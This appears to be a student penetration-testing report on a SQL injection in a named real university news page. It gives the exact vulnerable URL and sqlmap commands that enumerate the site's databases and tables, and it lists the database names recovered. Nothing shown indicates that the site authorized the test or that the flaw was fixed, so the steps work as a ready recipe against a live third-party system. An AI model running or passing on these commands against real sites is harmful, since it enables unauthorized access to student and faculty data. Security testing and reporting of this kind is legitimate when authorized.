# SQL Injection

### OVERVIEW OF THE VULNERABILITY:

SQL injection is a code injection technique that might destroy your database. SQL injection is one of the most common web hacking techniques. SQL injection is the placement of malicious code in SQL statements, via web page input.


### STEPS TO REPRODUCE:

1. Download and install the SQLMAP tool which is already pre-installed in Kali Linux.
2. Go to the URL: https://www.mafes.msstate.edu/news_item.php?id=478
3. command, **sqlmap --url https://www.mafes.msstate.edu/news_item.php?id=478 --dbs**

To list the Databases.
1. information_schema
2. webdb

4. Next, **sqlmap --url https://www.mafes.msstate.edu/news_item.php?id=478 --tables**

To list the Tables in columns.

### PROOF OF CONCEPT:

<img width="996" alt="Sql1" src="https://github.com/raja045/Web_Application_Penetration_Project/assets/94227376/4918f21b-b384-4252-96e2-58a4a2516cf6">

<img width="1120" alt="SQL2" src="https://github.com/raja045/Web_Application_Penetration_Project/assets/94227376/bcc71456-c0e1-4e8e-b066-05d163b2d23f">



### IMPACT :

Leakage of sensitive information of students and faculty.
Leakage of sensitive information of Research Areas and Area Names.




